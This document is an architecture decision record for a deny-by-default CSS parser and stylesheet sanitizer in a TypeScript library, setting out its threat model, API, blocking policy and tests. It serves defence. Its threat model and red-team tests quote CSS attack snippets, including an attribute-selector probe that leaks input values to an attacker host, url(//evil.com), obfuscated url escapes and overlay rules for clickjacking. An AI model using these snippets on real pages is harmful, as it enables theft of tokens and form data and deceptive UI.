# ADR 0003: Presentation-Only Pure CSS Parser and Stylesheet Sanitizer

- **Status:** Proposed
- **Date:** 2026-12-26
- **Deciders:** Samir Damle
- **Scope:** `@samirdamle/pure-parser/css` (completing the JS + HTML + CSS safe parser triad)

## Context

`@samirdamle/pure-parser` provides safe parsers for untrusted JavaScript (`./fn`) and HTML (`./html`). Untrusted styling (from LLM UI generation, user themes, or rich templates) introduces an equally dangerous attack surface when injected directly into a document `<style>` tag or `CSSStyleSheet`.

To complete the safe parsing triad (pure JS functions, presentation-only HTML, and presentation-only CSS), the library needs a deny-by-default CSS parser, inspector, and optional Constructable Stylesheet helper.

## Threat Model

Untrusted CSS can attack a host application even without JavaScript:

1. **Data exfiltration (side-channel stealing):**
   - Attribute-selector probes such as `input[value^="a"] { background: url("https://attacker.com/a"); }` leak CSRF tokens, emails, and form values.
   - `@import url(...)` and `@font-face { src: url(...) }` trigger unintended network requests and user tracking.
2. **UI redressing and clickjacking:**
   - `position: fixed; inset: 0; z-index: 999999;` overlays fake login dialogs or hides host controls.
   - `pointer-events`, `opacity: 0`, `cursor: url(...)`, and `content: url(...)` hijack user interactions or inject misleading text.
3. **Host-page bleed and selector escape:**
   - Unscoped selectors (`*`, `html`, `body`, `:root`, IDs, or unscoped class names) break host application layout and branding.
4. **Obfuscation and legacy execution:**
   - Hex/Unicode CSS escapes (`\75 rl(...)`, `\006a avascript:`) bypass naive regex sanitizers.
   - Legacy functions (`expression(...)`, `behavior`, `-moz-binding`) and unsafe URL schemes (`javascript:`, `vbscript:`, `data:`, protocol-relative `//`) execute code or load unsafe assets.
   - Custom property smuggling (`--x: url(...)` consumed via `var(--x)`) hides unsafe values across declarations.
5. **Resource exhaustion (DoS):**
   - Deeply nested at-rules, huge rule/declaration counts, comment bombs, and extreme filter/shadow values degrade rendering or crash the parser.

Out of scope:
- Defending against browser-engine GPU/rendering zero-days on valid presentation properties.
- Rewriting Tailwind utility strings (handled by `allowClasses` in `./html`).

## Parser Choice

| Option | Pros | Cons | Decision |
|---|---|---|---|
| `postcss` + strict selector/value lexer | Already installed transitively by `sanitize-html`; zero new runtime bloat in full installs; clean AST and source locations; universal ESM/CJS | Does not parse value/selector grammar into full sub-ASTs without small focused parsers | **Selected** (declare `postcss` directly in `package.json`) |
| `css-tree` | Full W3C value/selector AST | Extra dependency and larger bundle; looser error recovery can differ from browsers on malformed tokens | Alternative if value grammar grows beyond curated presentation rules |

Note: If `postcss` is used, `src/css.ts` will declare `postcss` directly in `package.json` dependencies (matching our `htmlparser2` practice) and must NOT import `acorn` or `sanitize-html`.

## Public API

Add entry point `@samirdamle/pure-parser/css` and attach helpers to `pureParser`:

```ts
export interface PureCssLimits {
  /** Maximum input CSS length in UTF-16 code units (default: 50_000) */
  maxCodeLength: number;
  /** Maximum CSS rules including at-rules (default: 500) */
  maxRules: number;
  /** Maximum total declarations across all rules (default: 2_000) */
  maxDeclarations: number;
  /** Maximum selector length per rule (default: 256) */
  maxSelectorLength: number;
  /** Maximum declaration value length (default: 1_000) */
  maxValueLength: number;
  /** Maximum at-rule nesting depth (default: 4) */
  maxNestingDepth: number;
}

export type PureCssAtRule = "media" | "supports" | "container" | "keyframes";

export interface PureCssOptions {
  /** Override allowed CSS property names (default: PRESENTATION_CSS_PROPERTIES) */
  allowedProperties?: string[];
  /** Allowed at-rules (default: [] — none allowed) */
  allowAtRules?: PureCssAtRule[];
  /** Optional container selector prefix (e.g. ".pp-card") to prevent host-page bleed */
  scope?: string;
  /** Allow https:// URLs in url() for approved properties (default: false) */
  allowUrls?: boolean;
  /** Allowed URL schemes when allowUrls is true (default: ["https"]) */
  allowedSchemes?: string[];
  /** Allow protocol-relative URLs when allowUrls is true (default: false) */
  allowProtocolRelative?: boolean;
  /** Allow !important declarations (default: false) */
  allowImportant?: boolean;
  /** Allow attribute selectors such as [type="text"] (default: false) */
  allowAttributeSelectors?: boolean;
  /** Allow ID selectors such as #header (default: false) */
  allowIdSelectors?: boolean;
  /** Allow global selectors (*, html, body, :root) (default: false) */
  allowGlobalSelectors?: boolean;
  /** Allow CSS custom properties (--*) and var() (default: false) */
  allowCustomProperties?: boolean;
  /** Optional class allowlist or prefix filter for class selectors */
  allowClasses?: boolean | string[] | RegExp | ((className: string) => boolean);
  /** Override DoS resource limits */
  limits?: Partial<PureCssLimits>;
  /** Throw PureParseError(code: "UNSAFE_CSS") when disallowed CSS is found (default: false) */
  strict?: boolean;
}

export interface PureCssRemovedProperty {
  selector: string;
  property: string;
  reason: string;
}

export interface PureCssReport {
  css: string;
  removedAtRules: string[];
  removedSelectors: string[];
  removedProperties: PureCssRemovedProperty[];
  removedValues: Array<{ property: string; reason: string }>;
  changed: boolean;
}

export function inspectPureCss(dirtyCss: string, options?: PureCssOptions): PureCssReport;
export function parsePureCss(dirtyCss: string, options?: PureCssOptions): string;
export function parsePureStyleSheet(dirtyCss: string, options?: PureCssOptions): CSSStyleSheet;
```

### Integration with Existing Modules
- Add `"UNSAFE_CSS"` to `PureParseErrorCode` in `src/errors.ts`.
- Add `css: typeof parsePureCss`, `inspectCss: typeof inspectPureCss`, and `styleSheet: typeof parsePureStyleSheet` to `pureParser` in `src/index.ts`.
- Add `"./css"` to `package.json` `exports` and `tsup.config.ts`.
- Extend `npm run verify:bundles` to confirm `dist/css.js` imports neither `acorn` nor `sanitize-html`.

## Default Security Policy (Deny-by-Default)

### 1. Input Validation and Normalization
- Require `typeof dirtyCss === "string"`, else throw `PureParseError(..., "INVALID_INPUT")`.
- Validate `limits` as positive integers (`UNSAFE_CONFIG`).
- Reject `dirtyCss.length > limits.maxCodeLength` (`INPUT_TOO_LARGE`).
- Reject syntax errors cleanly as `PureParseError(..., "SYNTAX_ERROR", loc)`.
- Decode CSS hex escapes (`\XXXXXX`) and line continuations on a shadow string before inspecting selectors, property names, and function names.
- Strip all CSS comments from emitted output.

### 2. At-Rules
- Default: **all at-rules removed**.
- Always forbidden even if configured (`UNSAFE_CONFIG`): `@import`, `@charset`, `@namespace`.
- `@font-face` is always blocked in v1 (prevents external font tracking).
- Opt-in via `allowAtRules`: `media`, `supports`, `container`, `keyframes`.
- Enforce `maxNestingDepth` (default `4`).
- Validate `@media` / `@supports` conditions against disallowed functions (`url`, `expression`, `var` unless enabled).

### 3. Selectors
- Split selector lists on top-level commas (respecting parentheses and quotes).
- Reject selector length exceeding `maxSelectorLength` (`RESOURCE_LIMIT`).
- By default, block:
  - Global selectors: `*`, `html`, `body`, `:root`, `:host` (unless `allowGlobalSelectors: true`).
  - Attribute selectors `[...]` (unless `allowAttributeSelectors: true`) to block exfiltration probes.
  - ID selectors `#id` (unless `allowIdSelectors: true`).
  - Dangerous functional pseudo-classes: `:is()`/`:where()`/`not()` args are validated recursively; block unknown or browser-prefixed pseudo-elements/classes.
- Optional `allowClasses` filters `.class` selectors consistently with `src/html.ts`.
- Allowed safe pseudo-classes: `:hover`, `:focus`, `:focus-visible`, `:active`, `:disabled`, `:first-child`, `:last-child`, `:only-child`, `:first-of-type`, `:last-of-type`, `:nth-child`, `:nth-of-type`, `:empty`.
- Allowed safe pseudo-elements: `::before`, `::after`, `::selection`, `::placeholder` (only with safe properties; `content` stays blocked by default).
- When `scope` is set (validated as a safe selector, e.g., `.pp-card`), prefix every kept selector as `${scope} ${selector}` (or `@scope (${scope}) { ... }` when explicitly requested in a future option). Validate `scope` itself cannot escape or contain commas/braces/semicolons (`UNSAFE_CONFIG`).

### 4. Properties (`PRESENTATION_CSS_PROPERTIES`)
Allowed by default (lowercased exact match):
- **Typography:** `color`, `font`, `font-family`, `font-size`, `font-style`, `font-weight`, `font-variant`, `line-height`, `letter-spacing`, `word-spacing`, `text-align`, `text-decoration`, `text-decoration-color`, `text-decoration-line`, `text-decoration-style`, `text-decoration-thickness`, `text-indent`, `text-overflow`, `text-transform`, `text-underline-offset`, `white-space`, `word-break`, `overflow-wrap`, `hyphens`, `vertical-align`, `list-style`, `list-style-type`, `list-style-position`
- **Box Model & Spacing:** `display` (block/inline/inline-block/flex/inline-flex/grid/inline-grid/none/table/table-row/table-cell), `box-sizing`, `width`, `min-width`, `max-width`, `height`, `min-height`, `max-height`, `aspect-ratio`, `margin`, `margin-top`, `margin-right`, `margin-bottom`, `margin-left`, `margin-inline`, `margin-block`, `padding`, `padding-top`, `padding-right`, `padding-bottom`, `padding-left`, `padding-inline`, `padding-block`, `overflow`, `overflow-x`, `overflow-y`
- **Flex & Grid:** `flex`, `flex-direction`, `flex-wrap`, `flex-flow`, `flex-grow`, `flex-shrink`, `flex-basis`, `align-items`, `align-self`, `align-content`, `justify-content`, `justify-items`, `justify-self`, `place-items`, `place-content`, `place-self`, `gap`, `row-gap`, `column-gap`, `grid`, `grid-template-columns`, `grid-template-rows`, `grid-template-areas`, `grid-column`, `grid-row`, `grid-area`, `order`
- **Visual Presentation:** `background`, `background-color`, `border`, `border-width`, `border-style`, `border-color`, `border-top`, `border-right`, `border-bottom`, `border-left`, `border-radius`, `border-top-left-radius`, `border-top-right-radius`, `border-bottom-right-radius`, `border-bottom-left-radius`, `border-collapse`, `border-spacing`, `outline`, `outline-width`, `outline-style`, `outline-color`, `outline-offset`, `box-shadow`, `text-shadow`, `opacity`, `visibility`, `table-layout`, `caption-side`

Explicitly **excluded** by default (UI redressing, exfiltration, execution):
- `position`, `z-index`, `inset`, `inset-block`, `inset-inline`, `top`, `right`, `bottom`, `left`
- `pointer-events`, `user-select`, `cursor`, `content`, `quotes`
- `background-image`, `background-position`, `background-repeat`, `background-size`, `background-attachment`, `mask`, `mask-image`, `clip-path`, `filter`, `backdrop-filter`, `mix-blend-mode`, `transform`
- `behavior`, `-moz-binding`, `all`
- Custom properties (`--*`) unless `allowCustomProperties: true`

### 5. Values and Functions
- Strip `!important` unless `allowImportant: true` (record in `removedValues` when stripped).
- Reject values exceeding `maxValueLength` (`RESOURCE_LIMIT`).
- Allowed safe CSS functions: `rgb()`, `rgba()`, `hsl()`, `hsla()`, `hwb()`, `lab()`, `lch()`, `oklab()`, `oklch()`, `color-mix()`, `calc()`, `min()`, `max()`, `clamp()`, `repeat()`, `minmax()`, `fit-content()`, `linear-gradient()`, `radial-gradient()`, `conic-gradient()`, `repeating-linear-gradient()`, `repeating-radial-gradient()`, `repeating-conic-gradient()`.
- Always blocked functions: `expression()`, `progid:`, `-moz-element()`, `src()`, `image-set()`, `cross-fade()`.
- `url()`:
  - Blocked by default (`allowUrls: false`).
  - When `allowUrls: true`, allow only if the decoded URL matches `allowedSchemes` (default `["https"]`), rejects `javascript:`, `vbscript:`, `data:`, `file:` (`UNSAFE_CONFIG`), and blocks protocol-relative `//` unless `allowProtocolRelative: true`.
- `var()` and `env()`: blocked unless `allowCustomProperties: true` (for `var()`). `env()` stays blocked.
- Reject `display` values outside the safe layout keyword set (no unexpected keywords).
- Emit normalized CSS via PostCSS AST serialization — never emit raw slices of `dirtyCss`.

### 6. Constructable Stylesheet Helper (`parsePureStyleSheet`)
- Calls `parsePureCss(dirtyCss, options)`.
- Checks `typeof CSSStyleSheet === "function"` and `typeof CSSStyleSheet.prototype.replaceSync === "function"`, throwing `PureParseError("CSSStyleSheet API is not available in this runtime", "UNSAFE_CONFIG")` in Node.js or older browsers.
- Creates a new `CSSStyleSheet()`, calls `sheet.replaceSync(safeCss)`, and returns `sheet`.
- Document clearly that `adoptedStyleSheets` can attach the returned sheet inside a Shadow DOM root for strongest isolation alongside `scope`.

## Module Layout

```
src/
  errors.ts          # Add "UNSAFE_CSS" to PureParseErrorCode
  css/
    index.ts         # Public parsePureCss, inspectPureCss, parsePureStyleSheet, options/types
    policy.ts        # PRESENTATION_CSS_PROPERTIES, safe functions/pseudo-classes, limits, CSS escape decoder
    selector.ts      # Safe selector parser, validator, class filter, and scope prefixer
    value.ts         # Value/function validator, URL scheme check, !important stripping
  index.ts           # Export CSS helpers and attach to pureParser
```

## Verification & Test Plan
- **Red-team security suite (`test/css-security.test.ts`):**
  - `@import`, `@font-face`, `@charset`, `@namespace` blocking
  - `input[value^="a"]` exfiltration selector blocking
  - `url(javascript:...)`, `url(data:...)`, `url(//evil.com)`, hex-escaped `\75 rl(...)`, and `expression(...)` blocking
  - `position: fixed`, `z-index`, `pointer-events`, `cursor: url(...)`, `content`, `background-image`, and `--custom` smuggling blocking
  - Global selector (`*`, `body`, `html`, `:root`) blocking and `scope` escaping attempts
  - DoS budget enforcement (`maxCodeLength`, `maxRules`, `maxDeclarations`, `maxSelectorLength`, `maxValueLength`, `maxNestingDepth`)
- **Functional suite (`test/css.test.ts`):**
  - Presentation properties, colors (`oklch`, `rgba`, `color-mix`), `calc`/`clamp`, gradients, flex/grid
  - `allowAtRules: ["media", "supports", "container", "keyframes"]`
  - `allowClasses`, `scope`, `allowUrls` with `https:`, `allowImportant`, `strict` mode & `inspectPureCss` report
  - `parsePureStyleSheet` mocked/environment-guard test
- **Fuzz suite (`test/fuzz.test.ts`):**
  - `fast-check` random CSS strings, escaped `url()` obfuscations, and selector fuzzing
- **Bundle isolation:** Extend `verify:bundles` so `dist/css.js` imports neither `acorn` nor `sanitize-html`.
- **Coverage target:** Maintain >= `90%` lines/statements/functions and >= `85%` branches across the entire repo.

## Consequences
- Completes the safe parser triad (`fn`, `html`, `css`) with uniform error codes, report APIs, strict mode, DoS budgets, and decoupled bundles.
- Defaults are safe for untrusted LLM and user-generated styles with explicit opt-ins for URLs, at-rules, custom properties, and attribute selectors.
- Reuses `postcss` (already in the dependency tree via `sanitize-html`), minimizing install footprint.
